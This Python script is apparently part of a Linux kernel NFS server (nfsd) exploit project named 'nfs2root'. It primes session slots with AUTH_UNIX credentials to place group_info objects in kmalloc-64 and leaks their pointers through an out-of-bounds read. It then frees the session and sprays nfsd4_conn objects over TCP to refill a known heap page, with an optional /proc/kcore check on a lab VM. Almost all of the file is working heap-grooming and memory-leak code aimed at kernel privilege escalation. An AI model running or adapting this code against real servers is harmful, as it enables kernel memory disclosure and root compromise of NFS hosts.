#!/usr/bin/env python3
"""gi_bait.py -- kmalloc-64 page baiting for the blind conn leak.

Idea (see lab/README.md, "page-level baiting"):

  * a session slot stores a copied `svc_cred`; for AUTH_UNIX with 14
    supplementary gids, `groups_alloc(14)` allocates a 64-byte
    `struct group_info` (8 + 14*4), i.e. a kmalloc-64 chunk;
  * the slot array is the OOB-read vehicle, so the `cr_group_info` pointers
    of the slots that follow the forged slot are leaked *inside the same
    page* -- no cross-cache page adjacency needed;
  * those pointers give us a kmalloc-64 page that our own group_info objects
    fill.  Destroying the session frees them all; spraying one `nfsd4_conn`
    per fresh TCP connection (nfsd4_sequence() calls alloc_conn() before
    anything else) then refills exactly that page with conns, at chunk
    addresses we already know.

The script is a lab instrument: `--kcore` uses /proc/kcore (root, on the
disposable VM) to verify the hypothesis.  The exploit itself never does this.

usage: sudo python3 experiments/gi_bait.py <host> [port] [options]
"""
import argparse
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import nfs2root_final as F                      # noqa: E402

OP_DESTROY = 44


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def q64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def heap(p):
    return F.HLO <= p < F.HHI


class KCore:
    """Minimal /proc/kcore reader (lab only)."""

    def __init__(self, path="/proc/kcore"):
        self.f = open(path, "rb", buffering=0)
        self.segs = []
        hdr = self.f.read(64)
        if hdr[:4] != b"\x7fELF":
            raise RuntimeError("not an ELF core")
        phoff = struct.unpack_from("<Q", hdr, 0x20)[0]
        phentsize = struct.unpack_from("<H", hdr, 0x36)[0]
        phnum = struct.unpack_from("<H", hdr, 0x38)[0]
        for i in range(phnum):
            self.f.seek(phoff + i * phentsize)
            ph = self.f.read(phentsize)
            if struct.unpack_from("<I", ph, 0)[0] != 1:      # PT_LOAD
                continue
            off = struct.unpack_from("<Q", ph, 0x08)[0]
            vaddr = struct.unpack_from("<Q", ph, 0x10)[0]
            filesz = struct.unpack_from("<Q", ph, 0x20)[0]
            self.segs.append((vaddr, vaddr + filesz, off))

    def read(self, addr, n):
        for lo, hi, off in self.segs:
            if lo <= addr and addr + n <= hi:
                self.f.seek(off + (addr - lo))
                return self.f.read(n)
        raise ValueError("no segment for %#x" % addr)


def groups_alloc_layout(blob):
    """Find leaked slot creds: uid in [1000,1084), gid 0, flavor AUTH_UNIX.

    Returns [(blob_off, uid, group_info_ptr)].  The offsets are discovered
    from the planted pattern rather than assumed, so a wrong stride/slot
    layout shows up as "nothing found" instead of bogus pointers.
    """
    out = []
    for o in range(0, len(blob) - 24):
        uid = u32(blob, o)
        if not (1000 <= uid < 1000 + 200):
            continue
        if u32(blob, o + 4) != 0:
            continue
        if u32(blob, o + 16) != F.AUTH_UNIX:
            continue
        out.append((o, uid, q64(blob, o + 8)))
    return out


def kcore_group_info(kc, ptr):
    try:
        raw = kc.read(ptr, 8 + 4 * 14)
    except ValueError:
        return None
    usage, ngroups = struct.unpack_from("<iI", raw, 0)
    gids = struct.unpack_from("<14I", raw, 8)
    return usage, ngroups, gids


def kcore_conn(kc, addr):
    """Return a short description if `addr` looks like a live nfsd4_conn."""
    try:
        raw = kc.read(addr, 0x40)
    except ValueError:
        return None
    q0, q8 = struct.unpack_from("<QQ", raw, 0)
    xp = struct.unpack_from("<Q", raw, 0x10)[0]
    nx, pr = struct.unpack_from("<QQ", raw, 0x18)
    cb = struct.unpack_from("<Q", raw, 0x28)[0]
    ses = struct.unpack_from("<Q", raw, 0x30)[0]
    flags = raw[0x38]
    if not (heap(xp) and heap(ses)):
        return None
    if not (F.MODLO <= cb < F.MODHI):
        return None
    if flags > 3:
        return None
    return dict(xp=xp, ses=ses, cb=cb, flags=flags, nx=nx, pr=pr, q0=q0, q8=q8)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--slots", type=int, default=F.NSLOTS,
                    help="bait session slots (default 84)")
    ap.add_argument("--j0", type=int, default=4)
    ap.add_argument("--gids", type=int, default=14,
                    help="supplementary gids; 14 -> group_info in kmalloc-64")
    ap.add_argument("--conns", type=int, default=192,
                    help="TCP connections sprayed after the bait is freed")
    ap.add_argument("--bait", action="store_true",
                    help="destroy the bait and spray conns (default: leak only)")
    ap.add_argument("--kcore", action="store_true",
                    help="verify with /proc/kcore (root, lab VM only)")
    ap.add_argument("--dump")
    args = ap.parse_args()

    F.DATALEN = int(os.environ.get("NFS2ROOT_DATALEN", str(F.DATALEN)), 0)
    nf = F.NFS(args.host, args.port)
    call = nf.call

    owner = b"gibait-" + os.urandom(6).hex().encode()
    r = call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                              + F.p64(int.from_bytes(os.urandom(8), "big"))
                              + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        print("[!] EXCHANGE_ID failed"); return 1
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        print("[!] carrier CREATE_SESSION failed"); return 1
    carrier = r[ops[0][2]:ops[0][2] + 16]
    seq = [1]
    def nextseq():
        seq[0] += 1
        return seq[0]

    r = call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, args.slots)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        print("[!] bait CREATE_SESSION failed (%s)" % st); return 1
    bsid = r[ops[0][2]:ops[0][2] + 16]
    maxreqs = u32(r, ops[0][2] + 44)
    print("[*] bait session %s maxreqs=%d gids=%d"
          % (bsid.hex(), maxreqs, args.gids))

    # Prime every slot with a distinct AUTH_UNIX cred -> one group_info each.
    for i in range(min(args.slots, maxreqs)):
        gids = [100 + args.gids * i + k for k in range(args.gids)]
        F.CRED[0] = (1000 + i, gids, ("c%03d" % i).encode())
        call(F.compound(b"", [F.sequence(bsid, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    print("[*] primed %d slots with %d-gid AUTH_UNIX creds"
          % (min(args.slots, maxreqs), args.gids))

    got = F.leak_once(nf, bsid, args.j0, 2, 3, True)
    if not got:
        print("[!] leak failed"); return 3
    sc, blob = got
    print("[*] leak: %d bytes (sc=%#x)" % (len(blob), sc))
    if args.dump:
        with open(args.dump, "wb") as fh:
            fh.write(blob)

    creds = groups_alloc_layout(blob)
    print("[*] slot creds in window: %d" % len(creds))
    pages = {}
    for o, uid, gi in creds:
        ok = heap(gi) and gi % 8 == 0
        page = gi & ~0xfff if ok else None
        print("    blob@%4d uid=%4d group_info=%#018x %s"
              % (o, uid, gi, ("page %#x chunk %#x" % (page, gi & 0xfff))
                 if ok else ""))
        if page is not None:
            pages.setdefault(page, []).append((o, uid, gi))

    if not pages:
        print("[!] no kmalloc-64 group_info pointer leaked")
        return 3
    page, hits = max(pages.items(), key=lambda kv: len(kv[1]))
    print("[*] chosen kmalloc-64 page %#x (%d leaked chunks: %s)"
          % (page, len(hits), ", ".join("%#x" % (g & 0xfff) for _, _, g in hits)))

    if args.kcore:
        kc = KCore()
        okc = 0
        for o, uid, gi in hits:
            gi_info = kcore_group_info(kc, gi)
            if gi_info is None:
                print("    [kcore] uid=%4d %#x unreadable" % (uid, gi))
                continue
            usage, ngroups, gids = gi_info
            exp = [100 + args.gids * (uid - 1000) + k for k in range(args.gids)]
            match = ngroups == args.gids and list(gids) == exp
            okc += 1 if match else 0
            print("    [kcore] uid=%4d %#x usage=%d ngroups=%d gids_match=%s"
                  % (uid, gi, usage, ngroups, match))
        print("[*] kcore: %d/%d group_info objects confirmed" % (okc, len(hits)))
        if okc == 0:
            return 4

    if not args.bait:
        return 0

    # ---- free the bait page, refill it with conns -------------------------
    r = call(F.compound(b"", [F.p32(OP_DESTROY) + bsid]))
    st, ops = F.walk(r)
    print("[*] DESTROY bait session -> %s" % (st if st is None else hex(st)))

    socks = []
    for _ in range(args.conns):
        try:
            s = F.NFS(args.host, args.port)
            rr = s.call(F.compound(b"", [F.sequence(carrier, nextseq(), 0, 0)]))
            st, o = F.walk(rr)
            if st != 0 or not o or o[0][1]:
                s.s.close()
                print("[!] conn spray stopped at %d (st=%s)" % (len(socks), st))
                break
            socks.append(s)
        except Exception as e:
            print("[!] conn spray error at %d: %r" % (len(socks), e))
            break
    print("[*] sprayed %d live conns" % len(socks))

    if not args.kcore:
        return 0

    kc = KCore()
    known = sorted(set(g & 0xfff for _, _, g in hits if (g & ~0xfff) == page))
    print("[*] kcore page %#x, %d previously-leaked chunks" % (page, len(known)))
    conns = []
    for off in range(0, 0x1000, 0x40):
        c = kcore_conn(kc, page + off)
        if c:
            conns.append((off, c))
    print("[*] conns on page: %d/%d" % (len(conns), 0x1000 // 0x40))
    for off, c in conns:
        mark = " (leaked group_info)" if off in known else ""
        print("    chunk %#05x xprt=%#x session=%#x cb=%#x flags=%d%s"
              % (off, c["xp"], c["ses"], c["cb"], c["flags"], mark))
    # longest run of consecutive conn chunks
    best = run = 0
    prev = None
    for off, _ in conns:
        run = run + 1 if prev is not None and off == prev + 0x40 else 1
        best = max(best, run)
        prev = off
    print("[*] longest consecutive conn run: %d chunks" % best)
    if best >= 3:
        print("[+] page is conn-filled: blind conn page confirmed")
    return 0 if best >= 3 else 5


if __name__ == "__main__":
    sys.exit(main())
